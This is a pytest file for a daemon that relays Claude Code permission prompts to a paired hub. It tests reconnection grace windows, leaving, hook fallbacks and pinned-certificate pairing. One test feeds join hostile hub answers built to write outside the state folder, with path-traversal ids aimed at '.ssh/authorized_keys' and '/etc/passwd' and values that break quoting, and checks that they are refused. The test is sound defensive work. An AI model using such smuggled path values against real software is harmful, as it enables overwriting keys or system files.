        await _answer(hub, frame, how="tap")
        assert await task == "allow"

    run(scenario, tmp_path)


def test_answered_in_the_terminal_is_resolved_on_the_hub(tmp_path):
    async def scenario(hub, n):
        answered_here = asyncio.Event()

        async def gone():
            return answered_here.is_set()

        task, frame = await _prompt(hub, n, tmp_path, gone=gone)
        answered_here.set()
        resolved = await hub.next("permission.resolved")
        assert (resolved["request_id"], resolved["how"]) == (frame["request_id"], "terminal")
        assert await task is None

    run(scenario, tmp_path)


def test_the_pending_prompt_is_in_the_snapshot(tmp_path):
    async def scenario(hub, n):
        task, frame = await _prompt(hub, n, tmp_path)
        snap = await hub.next("sessions")
        while not snap["sessions"][0]["pending"]:
            snap = await hub.next("sessions")
        assert snap["sessions"][0]["pending"]["request_id"] == frame["request_id"]
        await _answer(hub, frame, "deny")
        await task

    run(scenario, tmp_path)


def test_a_link_drop_mid_hold_hands_the_prompt_back_once_the_grace_window_passes(tmp_path):
    async def scenario(hub, n):
        n.grace = 0.8
        task, frame = await _prompt(hub, n, tmp_path)
        hub.refuse_with = nodelink.CLOSE_ALREADY_CONNECTED  # the hub does not come back
        await hub.ws.close(code=WSCloseCode.GOING_AWAY)
        await asyncio.sleep(0.4)
        assert not task.done()  # still held: a hub restart has the window to come back
        assert await asyncio.wait_for(task, 5) is None

    run(scenario, tmp_path)


def test_a_hub_back_within_the_grace_window_is_offered_the_same_prompt_again(tmp_path):
    async def scenario(hub, n):
        n.grace = 10
        n.backoff = lambda attempt: 0.1
        task, frame = await _prompt(hub, n, tmp_path)
        await hub.ws.close(code=WSCloseCode.GOING_AWAY)  # a hub restart
        again = await hub.next("permission.request", request_id=frame["request_id"])
        assert again["readable"] == frame["readable"] and again["deadline_ms"] < frame["deadline_ms"]
        pending = [s["pending"] for f in hub.seen if f["t"] == "sessions" for s in f["sessions"] if s["pending"]]
        assert pending and pending[-1]["request_id"] == frame["request_id"]
        assert not task.done()
        await hub.send("permission.holding", request_id=frame["request_id"])
        assert (await _answer(hub, frame, how="tap"))["ok"] is True
        assert await task == "allow"

    run(scenario, tmp_path)


def test_a_restarted_hub_whose_call_is_not_back_yet_gets_the_prompt_when_the_call_returns(tmp_path):
    """After a hub restart the page reconnects its call a moment after the node relinks: the prompt waits out the
    grace window for it, and is re-offered once the call is up."""
    async def scenario(hub, n):
        n.grace = 10
        n.backoff = lambda attempt: 0.1
        task, frame = await _prompt(hub, n, tmp_path)
        hub.call_up = False
        await hub.ws.close(code=WSCloseCode.GOING_AWAY)
        await hub.next("sessions")  # relinked
        await asyncio.sleep(0.5)
        assert not task.done()  # not handed back yet: the call may be on its way
        assert await hub.quiet("permission.request")  # nobody to ask yet
        await hub.send("call", up=True, approvals_terminal=False)
        again = await hub.next("permission.request", request_id=frame["request_id"])
        await hub.send("permission.holding", request_id=again["request_id"])
        assert (await _answer(hub, frame, how="tap"))["ok"] is True
        assert await task == "allow"

    run(scenario, tmp_path)


def test_a_hub_back_without_a_call_hands_the_prompt_back_after_the_grace_window(tmp_path):
    async def scenario(hub, n):
        n.grace = 0.8
        n.backoff = lambda attempt: 0.1
        task, frame = await _prompt(hub, n, tmp_path)
        hub.call_up = False
        await hub.ws.close(code=WSCloseCode.GOING_AWAY)
        assert await asyncio.wait_for(task, 5) is None

    run(scenario, tmp_path)


def test_a_hub_back_with_approvals_in_terminals_hands_the_prompt_back_at_once(tmp_path):
    async def scenario(hub, n):
        n.grace = 10
        n.backoff = lambda attempt: 0.1
        task, frame = await _prompt(hub, n, tmp_path)
        hub.approvals_terminal = True
        await hub.ws.close(code=WSCloseCode.GOING_AWAY)
        assert await asyncio.wait_for(task, 3) is None

    run(scenario, tmp_path)


def test_a_revoked_node_hands_its_prompts_back_at_once(tmp_path):
    async def scenario(hub, n):
        n.grace = 10
        task, frame = await _prompt(hub, n, tmp_path)
        await hub.send("unpaired")
        assert await asyncio.wait_for(task, 3) is None

    run(scenario, tmp_path)


def test_a_node_that_left_takes_no_answer_and_sends_nothing_more(tmp_path):
    """`pointe node leave` with a prompt waiting on the hub: the prompt is its terminal's again, at once."""
    async def scenario(hub, n):
        n.grace = 10
        task, frame = await _prompt(hub, n, tmp_path)
        await asyncio.wait_for(n.held["sess-1"].holding.wait(), 2)  # the hub has it: nothing else hands it back
        assert await n.leave() is True
        assert await asyncio.wait_for(task, 1) is None  # with no word from the hub
        heard = []
        n._deliver = lambda frame: heard.append(frame)
        await hub.send("send", req="r1", id=hub.hub_id("sess-1"), text="run the tests")
        await hub.next("bye")
        assert await hub.quiet("sessions", 0.4) and heard == []
        assert not n._forwarding() and not await n._send("sessions", sessions=[]) and not await n._send_raw("{}")
        assert await n.hold(n.registry.sessions["sess-1"], *READABLE) is None  # nor is a new one asked there

    run(scenario, tmp_path)


@pytest.mark.parametrize("stuck", ["a frame before it", "the hub reads nothing"])
def test_a_node_leaves_at_once_though_nothing_gets_through_to_its_hub(tmp_path, monkeypatch, stuck):
    async def never(*_a, **_k):
        await asyncio.Event().wait()

    async def scenario(hub, n):
        n.grace = 10
        monkeypatch.setattr(node, "TELL_SECS", 0.05, raising=False)
        task, frame = await _prompt(hub, n, tmp_path)
        await asyncio.wait_for(n.held["sess-1"].holding.wait(), 2)
        real = n.ws.send_str
        if stuck == "a frame before it":
            await n._send_lock.acquire()
        else:
            n.ws.send_str = never
        leaving = asyncio.create_task(n.leave())
        assert await asyncio.wait_for(task, 1) is None  # its prompt is its terminal's again before anybody is told
        assert node.pairing(n.state) is None
        assert await asyncio.wait_for(leaving, 2) is (stuck == "a frame before it")
        n.ws.send_str = real

    run(scenario, tmp_path)


def test_prompts_of_one_session_are_held_one_at_a_time(tmp_path):
    async def scenario(hub, n):
        task, frame = await _prompt(hub, n, tmp_path)
        second = asyncio.create_task(n.hold(n.registry.sessions["sess-1"], *READABLE))
        assert await hub.quiet("permission.request", 0.4)
        await _answer(hub, frame, "deny")
        await task
        frame2 = await hub.next("permission.request")
        assert frame2["request_id"] != frame["request_id"]
        await hub.send("permission.holding", request_id=frame2["request_id"])
        await _answer(hub, frame2, how="tap")
        assert await second == "allow"

    run(scenario, tmp_path)


# ---------- the real scripts against a running node ----------


def _trimmed_path(tmp: Path, without: tuple[str, ...]) -> str:
    """A PATH with the tools the hook uses, minus `without`."""
    bindir = tmp / ("bin-without-" + "-".join(without))
    bindir.mkdir(exist_ok=True)
    for tool in ("bash", "cat", "curl", "grep", "pgrep", "dirname", "cut", "sort", "awk", "find", "tail", "tr", "head",
                 "lsof", "ss", "python3", "env", "readlink", "sed", "basename", "git", "ps"):
        found = shutil.which(tool)
        if found and tool not in without and not (bindir / tool).exists():
            (bindir / tool).symlink_to(found)
    return str(bindir)


@pytest.fixture
def served(tmp_path):
    """A node serving on a free port, linked to a fake hub, in a thread with its own loop."""
    import threading

    import uvicorn

    port = _free_port()
    ready, box = threading.Event(), {}

    def thread():
        async def go():
            hub = FakeHub(tmp_path)
            await hub.start()
            state = tmp_path / "state"
            _pair(state, hub)
            (state / "token").write_text("t0k3n")
            n = node.Node(state, port=port)
            server = uvicorn.Server(uvicorn.Config(n.app(), host="127.0.0.1", port=port, log_level="warning"))
            box.update(hub=hub, node=n, server=server, loop=asyncio.get_running_loop())
            serving = asyncio.create_task(server.serve())
            await asyncio.wait_for(n.linked.wait(), 10)
            while not server.started:
                await asyncio.sleep(0.05)
            (state / "daemon.pid").write_text(str(os.getpid()))
            ready.set()
            await serving
            await hub.stop()

        asyncio.run(go())

    t = threading.Thread(target=thread, daemon=True)
    t.start()
    assert ready.wait(15)
    box["port"], box["state"], box["tmp"] = port, tmp_path / "state", tmp_path
    yield box
    box["server"].should_exit = True
    t.join(10)


def _on(box, coro):
    return asyncio.run_coroutine_threadsafe(coro, box["loop"]).result(10)


def _env(box, path: str | None = None) -> dict:
    env = {**os.environ, "CLAUDE_VOICE_STATE": str(box["state"]), "CLAUDE_VOICE_DAEMON_PORT": str(box["port"])}
    if path:
        env["PATH"] = path
    return env


def test_register_session_and_status_work_against_the_node(served):
    (served["tmp"] / "home" / "projects").mkdir(parents=True)
    env = {**_env(served), "CLAUDE_CODE_SESSION_ID": "real-1", "CLAUDE_CONFIG_DIR": str(served["tmp"] / "home")}
    out = subprocess.run([str(ROOT / "bin" / "register-session"), "--name", "ledger"], env=env, cwd=served["tmp"],
                         capture_output=True, text=True, stdin=subprocess.DEVNULL, timeout=20)
    assert out.returncode == 0, out.stderr
    assert json.loads(out.stdout)["name"] == "ledger"
    assert served["node"].registry.sessions["real-1"].named_by == "user"
    import urllib.request

    request = urllib.request.Request(f"http://127.0.0.1:{served['port']}/voice/status",
                                     headers={"Authorization": "Bearer t0k3n"})
    status = json.loads(urllib.request.urlopen(request, timeout=5).read())
    assert status["node"] is True and status["hub"] == "studio" and status["link"] == "up"
    assert status["connected"] is True and [s["name"] for s in status["sessions"]] == ["ledger"]
    with pytest.raises(urllib.error.HTTPError):
        urllib.request.urlopen(f"http://127.0.0.1:{served['port']}/voice/status", timeout=5)
    off = subprocess.run([str(ROOT / "bin" / "pointe"), "auto-join", "off"], env=_env(served), capture_output=True,
                         text=True, stdin=subprocess.DEVNULL, timeout=30)
    assert off.returncode == 0 and "no longer join by themselves" in off.stdout, off.stderr
    auto = _on(served, served["node"].register(_body(served["tmp"], "auto-1", auto=True)))
    assert auto["joined"] is False and "auto-1" not in served["node"].registry.sessions, "the setting holds on a node"


def test_a_session_that_left_before_its_join_arrived_stays_off_a_node(served):
    env = {**_env(served), "CLAUDE_CODE_SESSION_ID": "late-1", "CLAUDE_PID": "4242", "CLAUDE_CODE_MESSAGING_SOCKET": "/tmp/s"}
    subprocess.run([str(ROOT / "bin" / "claude-voice-attach"), "off"], env=env, capture_output=True, timeout=30)
    late = _on(served, served["node"].register(_body(served["tmp"], "late-1", auto=True)))
    assert late["joined"] is False and "late-1" not in served["node"].registry.sessions


def _hook(served, path: str | None) -> subprocess.CompletedProcess:
    payload = {"session_id": "sess-1", "tool_name": "Bash", "tool_input": READABLE[1], "hook_event_name": "PermissionRequest"}
    return subprocess.Popen([str(ROOT / "bin" / "voice-permission-hook")], env=_env(served, path), stdin=subprocess.PIPE,
                            stdout=subprocess.PIPE, text=True), payload


def _approve_through_the_real_hook(served, path: str | None) -> str:
    hub = served["hub"]
    if "sess-1" not in served["node"].registry.sessions:
        _on(served, served["node"].register(_body(served["tmp"])))
    proc, payload = _hook(served, path)
    proc.stdin.write(json.dumps(payload))
    proc.stdin.close()

    async def answer():
        try:
            frame = await hub.next("permission.request", 4)
        except asyncio.TimeoutError:
            return
        await hub.send("permission.holding", request_id=frame["request_id"])
        await _answer(hub, frame, how="tap")

    _on(served, answer())
    out = proc.stdout.read()
    proc.wait(10)
    return out


def test_the_real_hook_gets_the_hubs_tap_with_lsof(served):
    if not shutil.which("lsof"):
        pytest.skip("no lsof here")
    out = _approve_through_the_real_hook(served, None)
    assert json.loads(out)["hookSpecificOutput"]["decision"] == {"behavior": "allow"}


@pytest.mark.slow
def test_the_real_hook_without_lsof_falls_back_to_ss_then_proc(served):
    with_ss = shutil.which("ss")
    out = _approve_through_the_real_hook(served, _trimmed_path(served["tmp"], ("lsof",)))
    if with_ss or Path("/proc/net/tcp").exists():
        assert json.loads(out)["hookSpecificOutput"]["decision"] == {"behavior": "allow"}
    else:  # macOS without lsof: no way to tell who holds the port, so nothing is forwarded (fail closed)
        assert out == ""
    out = _approve_through_the_real_hook(served, _trimmed_path(served["tmp"], ("lsof", "ss")))
    if Path("/proc/net/tcp").exists():
        assert json.loads(out)["hookSpecificOutput"]["decision"] == {"behavior": "allow"}
    else:
        assert out == ""


def test_the_hook_does_not_answer_for_a_squatter_on_the_port(served):
    (served["state"] / "daemon.pid").write_text("1")  # not the process that listens
    proc, payload = _hook(served, None)
    out, _ = proc.communicate(json.dumps(payload), timeout=10)
    assert out == "" and _on(served, served["hub"].quiet("permission.request", 0.5))


# ---------- refusing to share the port with a real daemon ----------

class _FakeDaemon:
    """Something that answers /voice/health as the daemon does: {"ok": true}, no "node"."""

    def __init__(self, port: int):
        import http.server
        import threading

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                body = b'{"ok": true}'
                self.send_response(200)
                self.send_header("content-type", "application/json")
                self.end_headers()
                self.wfile.write(body)

            def log_message(self, *a):
                pass

        self.server = http.server.HTTPServer(("127.0.0.1", port), Handler)
        threading.Thread(target=self.server.serve_forever, daemon=True).start()

    def close(self):
        self.server.shutdown()
        self.server.server_close()


def test_voice_node_refuses_to_start_beside_a_real_daemon(tmp_path):
    port = _free_port()
    daemon = _FakeDaemon(port)
    try:
        state = tmp_path / "state"
        state.mkdir()
        (state / "node.json").write_text(json.dumps({"id": "x", "name": "devbox", "hub": {"id": "h", "name": "studio"}}))
        (state / "daemon.pid").write_text(str(os.getpid()))
        env = {**os.environ, "CLAUDE_VOICE_STATE": str(state), "CLAUDE_VOICE_DAEMON_PORT": str(port)}
        out = subprocess.run([str(ROOT / "bin" / "voice-node"), "ensure"], env=env, capture_output=True, text=True,
                             timeout=30)
        assert out.returncode == 1 and "daemon" in out.stderr and "voice-daemon stop" in out.stderr
        out = subprocess.run([sys.executable, str(ROOT / "pointe" / "node.py"), "serve", "--port", str(port)], env=env,
                             capture_output=True, text=True, timeout=30)
        assert out.returncode != 0 and "voice-daemon stop" in out.stderr
    finally:
        daemon.close()


def test_voice_daemon_on_a_node_runs_the_node_instead(tmp_path):
    state = tmp_path / "state"
    state.mkdir()
    (state / "node.json").write_text(json.dumps({"id": "x", "name": "devbox", "hub": {"id": "h", "name": "studio"}}))
    env = {**os.environ, "CLAUDE_VOICE_STATE": str(state), "CLAUDE_VOICE_DAEMON_PORT": str(_free_port())}
    out = subprocess.run([str(ROOT / "bin" / "voice-daemon"), "status"], env=env, capture_output=True, text=True,
                         timeout=10)
    assert "node" in out.stdout and "studio" in out.stdout


def test_voice_open_on_a_node_says_where_the_call_is(tmp_path):
    state = tmp_path / "state"
    state.mkdir()
    (state / "node.json").write_text(json.dumps({"id": "x", "name": "devbox", "hub": {"id": "h", "name": "studio"}}))
    out = subprocess.run([str(ROOT / "bin" / "voice-open")], env={**os.environ, "CLAUDE_VOICE_STATE": str(state)},
                         capture_output=True, text=True, timeout=10)
    assert out.returncode == 0 and "the call is on studio" in out.stdout


# ---------- pairing ----------

def _invite(hub: FakeHub, code: str = "K7PQ-2MXD", fp: str | None = None) -> str:
    return f"pointe://hub?v=1&host=127.0.0.1&port={hub.port}&fp={fp or hub.fp}&code={code}"


def test_join_reads_the_invite_with_the_one_parser_the_hub_writes_for():
    assert not hasattr(node_cli, "parse_invite")  # one parser: nodelink's, beside the line's format
    got = nodelink.parse_invite("pointe://hub?v=1&host=studio.ts.net&port=7443&fp=" + "AB" * 32 + "&code=K7PQ-2MXD")
    assert got == {"host": "studio.ts.net", "port": 7443, "fp": "ab" * 32, "code": "K7PQ-2MXD", "routes": []}  # a pasted fp in caps pins
    for bad in ("https://x", "pointe://pair?v=1&host=a&port=1&fp=ab&code=x", "pointe://hub?v=1&host=a&port=x&fp=ab&code=c"):
        with pytest.raises(ValueError):
            nodelink.parse_invite(bad)


def _join(tmp: Path, hub: FakeHub, invite: str, *extra) -> subprocess.CompletedProcess:
    state = tmp / "state"
    env = {**os.environ, "CLAUDE_VOICE_STATE": str(state), "CLAUDE_VOICE_DAEMON_PORT": str(_free_port())}
    return subprocess.run([sys.executable, str(ROOT / "pointe" / "node_cli.py"), "join", invite, "--name", "devbox", "--no-start", *extra],
                          env=env, capture_output=True, text=True, timeout=30)


def _with_hub(tmp: Path, then, **options):
    import threading

    box, ready = {}, threading.Event()

    def thread():
        async def go():
            hub = FakeHub(tmp, **options)
            await hub.start()
            box["hub"], box["loop"], box["stop"] = hub, asyncio.get_running_loop(), asyncio.Event()
            ready.set()
            await box["stop"].wait()
            await hub.stop()

        asyncio.run(go())

    t = threading.Thread(target=thread, daemon=True)
    t.start()
    assert ready.wait(10)
    try:
        return then(box["hub"])
    finally:
        box["loop"].call_soon_threadsafe(box["stop"].set)
        t.join(10)


def test_join_pins_the_hub_pairs_and_writes_its_key_0600(tmp_path):
    def then(hub):
        out = _join(tmp_path, hub, _invite(hub))
        assert out.returncode == 0, out.stderr
        assert "Paired with studio" in out.stdout and "Anthropic, Soniox" in out.stdout
        assert nodelink.fingerprint(hub.key) in out.stdout
        state = tmp_path / "state"
        config = json.loads((state / "node.json").read_text())
        assert config["id"] == hub.node_id and config["hub"]["fp"] == hub.fp and config["hub"]["port"] == hub.port
        key = state / "node_keys" / hub.HUB["id"]
        assert key.read_text().strip() == hub.key and key.stat().st_mode & 0o777 == 0o600
        assert hub.pairs[0]["name"] == "devbox" and hub.pairs[0]["os"] in ("linux", "macos")
        again = _join(tmp_path, hub, _invite(hub))
        assert again.returncode != 0 and "pointe node leave" in again.stderr

    _with_hub(tmp_path, then)


def test_join_takes_the_name_the_hub_gave_this_machine(tmp_path):
    def then(hub):
        hub.named = "buildbox"  # pointe hub invite --name buildbox wins over the --name typed here
        out = _join(tmp_path, hub, _invite(hub))
        assert out.returncode == 0, out.stderr
        assert "Paired with studio as buildbox" in out.stdout
        assert json.loads((tmp_path / "state" / "node.json").read_text())["name"] == "buildbox"

    _with_hub(tmp_path, then)


def test_join_refuses_a_hub_whose_certificate_is_not_in_the_invite(tmp_path):
    def then(hub):
        out = _join(tmp_path, hub, _invite(hub, fp="00" * 32))
        assert out.returncode != 0 and "not the one in the invite" in out.stderr
        assert not hub.pairs  # nothing was sent

    _with_hub(tmp_path, then)


def test_join_prints_the_hubs_refusal(tmp_path):
    def then(hub):
        out = _join(tmp_path, hub, _invite(hub, code="WRONG-CODE"))
        assert out.returncode != 0 and "wrong code" in out.stderr
        assert not (tmp_path / "state" / "node.json").exists()

    _with_hub(tmp_path, then)


def test_leave_deletes_the_pairing(tmp_path):
    def then(hub):
        assert _join(tmp_path, hub, _invite(hub)).returncode == 0
        state = tmp_path / "state"
        env = {**os.environ, "CLAUDE_VOICE_STATE": str(state), "CLAUDE_VOICE_DAEMON_PORT": str(_free_port())}
        status = subprocess.run([sys.executable, str(ROOT / "pointe" / "node_cli.py"), "status"], env=env, capture_output=True,
                                text=True, timeout=30)
        assert "studio" in status.stdout and nodelink.fingerprint(hub.key) in status.stdout
        assert "not running" in status.stdout
        out = subprocess.run([sys.executable, str(ROOT / "pointe" / "node_cli.py"), "leave"], env=env, capture_output=True, text=True,
                             timeout=30)
        assert out.returncode == 0, out.stderr
        assert not (state / "node.json").exists() and not list((state / "node_keys").iterdir())

    _with_hub(tmp_path, then)


def test_join_refuses_where_a_daemon_runs(tmp_path):
    port = _free_port()
    daemon = _FakeDaemon(port)
    try:
        def then(hub):
            state = tmp_path / "state"
            state.mkdir()
            (state / "daemon.pid").write_text(str(os.getpid()))
            env = {**os.environ, "CLAUDE_VOICE_STATE": str(state), "CLAUDE_VOICE_DAEMON_PORT": str(port)}
            out = subprocess.run([sys.executable, str(ROOT / "pointe" / "node_cli.py"), "join", _invite(hub), "--no-start"], env=env,
                                 capture_output=True, text=True, timeout=30)
            assert out.returncode != 0 and "voice-daemon stop" in out.stderr and not hub.pairs

        _with_hub(tmp_path, then)
    finally:
        daemon.close()


@pytest.mark.skipif(not shutil.which("uv"), reason="bin/pointe runs the node's commands with uv")
def test_pointe_node_runs_join_status_and_leave(tmp_path):
    """The command a person types: bin/pointe node <command>, in the node's own environment."""
    env = {**os.environ, "CLAUDE_VOICE_STATE": str(tmp_path / "state"), "CLAUDE_VOICE_DAEMON_PORT": str(_free_port())}
    status = subprocess.run([str(ROOT / "bin" / "pointe"), "node", "status"], env=env, capture_output=True, text=True,
                            timeout=300)
    assert status.returncode == 0 and "not paired with a hub" in status.stdout, status.stderr[-400:]
    joined = subprocess.run([str(ROOT / "bin" / "pointe"), "node", "join", "pointe://pair?v=1"], env=env,
                            capture_output=True, text=True, timeout=120)
    assert joined.returncode != 0 and "not a Pointe hub invite" in joined.stderr, joined.stderr[-400:]


def test_leave_says_whether_the_hub_was_told(tmp_path):
    async def scenario(hub, n):
        assert await n.leave() is True  # linked: `bye` went out, so the hub forgets this machine too
        assert (await hub.next("bye"))["t"] == "bye"

    run(scenario, tmp_path)


def test_leave_with_the_link_down_says_the_hub_was_not_told(tmp_path):
    async def go():
        n = node.Node(tmp_path / "state", port=0)
        return await n.leave()

    (tmp_path / "state").mkdir()
    assert asyncio.run(go()) is False


def test_leave_tells_the_owner_to_revoke_on_the_hub_when_the_hub_was_not_told(tmp_path, monkeypatch, capsys):
    """After pointe pair rotate the node cannot reach the hub: leave must not read as if the hub forgot it."""
    state = tmp_path / "state"
    state.mkdir()
    (state / "node.json").write_text(json.dumps({"name": "devbox", "hub": {"id": "h1", "name": "studio"}}))
    monkeypatch.setattr(node_cli, "_local", lambda *a, **k: {"left": True, "told_hub": False})
    monkeypatch.setattr(node_cli.subprocess, "run", lambda *a, **k: None)
    node_cli.leave(state, 0)
    out = capsys.readouterr().out
    assert "Left studio" in out and "pointe hub revoke devbox" in out


# ---------- join: what the hub's pairing answer may name (node_cli.join) ----------

FP = "ab" * 32
GOOD = {"node_id": "0123456789abcdef", "node_key": "cd" * 32, "name": "devbox",
        "hub": {"id": "fedcba9876543210", "name": "studio"}, "vendors": []}


def _join_with(monkeypatch, tmp_path, answer: dict):
    """node_cli.join against a hub whose certificate matches the invite and whose pairing answer is `answer`."""
    async def pair_request(invited, body):
        return answer

    monkeypatch.setattr(node_cli, "peer_fingerprint", lambda host, port, timeout=10: FP)
    monkeypatch.setattr(node_cli, "_daemon_here", lambda port: False)
    monkeypatch.setattr(node_cli, "can_tell_who_listens", lambda: True)
    monkeypatch.setattr(node_cli, "_pair_request", pair_request)
    state = tmp_path / "home" / ".claude-voice"
    node_cli.join(f"pointe://hub?v={nodelink.INVITE_VERSION}&host=studio.example.internal&port=7443&fp={FP}&code=K7PQ-2MXD",
                  None, state=state, port=0, start=False)
    return state


def test_join_writes_the_pairing_a_hub_answers(tmp_path, monkeypatch):
    state = _join_with(monkeypatch, tmp_path, GOOD)
    assert (state / "node_keys" / "fedcba9876543210").read_text() == "cd" * 32
    assert json.loads((state / "node.json").read_text())["hub"]["id"] == "fedcba9876543210"


@pytest.mark.parametrize("bad", [
    {"hub": {"id": "../../.ssh/authorized_keys", "name": "studio"}},
    {"hub": {"id": "../../../../tmp/x", "name": "studio"}},
    {"hub": {"id": "/etc/passwd", "name": "studio"}},
    {"hub": {"id": "fedcba987654321", "name": "studio"}},  # one short
    {"hub": {"id": 1234, "name": "studio"}},
    {"hub": {"id": "fedcba9876543210", "name": "a\"b"}},  # bin/voice-node reads node.json with sed
    {"hub": {"id": "fedcba9876543210", "name": "x\n"}},
    {"hub": {"id": "fedcba9876543210"}},
    {"node_key": "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExample"},
    {"node_id": "../node"},
    {"node_id": "0123456789abcde"},
    {"name": "../../evil"},
    {"name": "x" * 200},
])
def test_join_refuses_a_hub_answer_that_names_a_path_or_breaks_a_format_and_writes_nothing(tmp_path, monkeypatch, bad):
    with pytest.raises(SystemExit):
        _join_with(monkeypatch, tmp_path, {**GOOD, **bad})
    assert not (tmp_path / "home" / ".ssh").exists()
    written = [p for p in tmp_path.rglob("*") if p.is_file()]
    assert written == [], written


# ---------- bin/voice-node's start: the last run's log, and this start's token ----------

def _voice_node_rig(tmp_path, token_ok: bool):
    """bin/voice-node ensure with stand-ins: a uv that syncs nothing, a node env whose python makes the token (or
    fails to) and whose serve dies at once, as a crash does, and an openssl that fails. Nothing reaches the network."""
    state, fake = tmp_path / "state", tmp_path / "bin"
    state.mkdir()
    fake.mkdir()
    (state / "node.json").write_text(json.dumps({"id": "x", "name": "devbox", "hub": {"id": "h", "name": "studio"}}))
    (fake / "uv").write_text("#!/bin/sh\nexit 0\n")
    (fake / "openssl").write_text("#!/bin/sh\nexit 1\n")
    python = state / "node-env" / "bin" / "python"
    python.parent.mkdir(parents=True)
    token = "echo 0123456789abcdef0123456789abcdef0123456789abcdef" if token_ok else "exit 1"
    python.write_text(f'#!/bin/sh\ncase "$*" in *secrets*) {token};; *) echo "Traceback: this run crashed"; exit 1;; esac\n')
    for f in (fake / "uv", fake / "openssl", python):
        f.chmod(0o755)
    env = {**os.environ, "CLAUDE_VOICE_STATE": str(state), "CLAUDE_VOICE_DAEMON_PORT": str(_free_port()),
           "PATH": f"{fake}{os.pathsep}{os.environ['PATH']}"}
    return state, lambda: subprocess.run([str(ROOT / "bin" / "voice-node"), "ensure"], env=env, capture_output=True,
                                         text=True, timeout=60)


def test_a_node_start_keeps_the_last_runs_log_beside_the_new_one(tmp_path):
    state, ensure = _voice_node_rig(tmp_path, token_ok=True)
    (state / "daemon.log").write_text("the run before: Traceback (most recent call last)\n")
    assert ensure().returncode == 1  # the stand-in serve crashes
    assert (state / "daemon.log.1").read_text() == "the run before: Traceback (most recent call last)\n"
    assert oct((state / "daemon.log.1").stat().st_mode & 0o777) == "0o600"  # it holds session content
    assert "this run crashed" in (state / "daemon.log").read_text()
    ensure()
    assert "the run before" not in (state / "daemon.log.1").read_text(), "one run kept, not every run"


def test_a_node_start_whose_token_step_fails_leaves_no_empty_token_and_does_not_start(tmp_path):
    state, ensure = _voice_node_rig(tmp_path, token_ok=False)
    (state / "token").write_text("the last start's token\n")
    out = ensure()
    assert out.returncode == 1 and "token" in out.stderr and "pointe doctor" in out.stderr
    assert (state / "token").read_text() == "the last start's token\n" and not (state / "token.new").exists()
    assert not (state / "daemon.log").exists(), "serve never started"
